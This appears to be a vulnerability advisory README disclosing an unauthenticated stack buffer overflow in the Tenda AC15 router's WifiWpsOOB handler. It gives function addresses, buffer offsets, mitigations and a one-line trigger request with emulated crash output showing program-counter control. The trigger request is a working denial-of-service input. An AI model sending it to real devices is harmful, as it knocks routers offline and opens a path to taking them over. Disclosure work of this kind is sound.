# Tenda AC15 — Pre-Authentication Stack Buffer Overflow in `WifiWpsOOB` (`index`)

| Field | Value |
|---|---|
| **Product** | Tenda AC15 (AC1900 wireless router) |
| **Firmware** | V15.03.05.19 |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-121 — Stack-based Buffer Overflow (`sprintf` with attacker string) |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = **8.1 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Saved return address control (`pc = 0x41414140`) and denial of service of the root httpd |
| **Status** | Confirmed (vendor httpd under qemu-arm-static) |
| **CVE ID** | *Queued — VulDB submission rate limit* |
| **Disclosure** | Public advisory (this repository) |

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/wifiwpsoob_overflow.py` | Sends the control and overflow requests |
| `evidence/terminal-ac15-wps-oob.png` | Terminal capture of control / boundary / trigger |

---

## 1. Summary

`/goform/WifiWpsOOB/x.jpg` is reachable without a session cookie. `formWifiWpsOOB`
(`0x9b940`) reads the `index` parameter and builds a string with
`sprintf(fp-0x1c, "%s;%s", index, "0")` (`0x9ba68` / `0x9bb48`) into a short stack
buffer whose saved `pc` sits at `fp`. The function has no stack canary.

- 31-byte index → partial overwrite (`si_addr=0x3b414140`)
- 36-byte index → saved `pc = 0x41414140`

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `formWifiWpsOOB` (`0x9b940`, size 776) |
| Sink | `sprintf(fp-0x1c, "%s;%s", index, "0")` (`0x9ba68`, `0x9bb48`) |
| Saved `pc` | at `fp`, ~32 bytes from the buffer |

## 3. Proof of concept

```
GET /goform/WifiWpsOOB/x.jpg?index=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

Observed (vendor httpd, qemu-arm-static):

```
control  index=1    http=200  alive=yes
i31      A*31       http=200  alive=no   si_addr=0x3b414140
i36      A*36       http=200  alive=no   si_addr=0x41414140
```

## 4. Impact

- Unauthenticated stack corruption in the root web server.
- Saved return address / program counter control.
- Denial of service of the management plane.
- No ROP chain or code execution was constructed.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: bound the `index` parameter (numeric check), replace `sprintf`
  with a length-limited format, and require authentication for `WifiWpsOOB`.

## 6. Evidence and limitations

- Dynamic: control / boundary / trigger runs on the vendor `httpd`.
- Not exercised: physical hardware, WAN-side reachability, ROP beyond the marker PC.

## 7. Timeline

- 2026-12-02 — reproduced; advisory prepared.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

![Figure 1](evidence/terminal-ac15-wps-oob.png)

*Figure 1 — pre-auth control alive; 31/36-byte index overwrite the saved pc.*
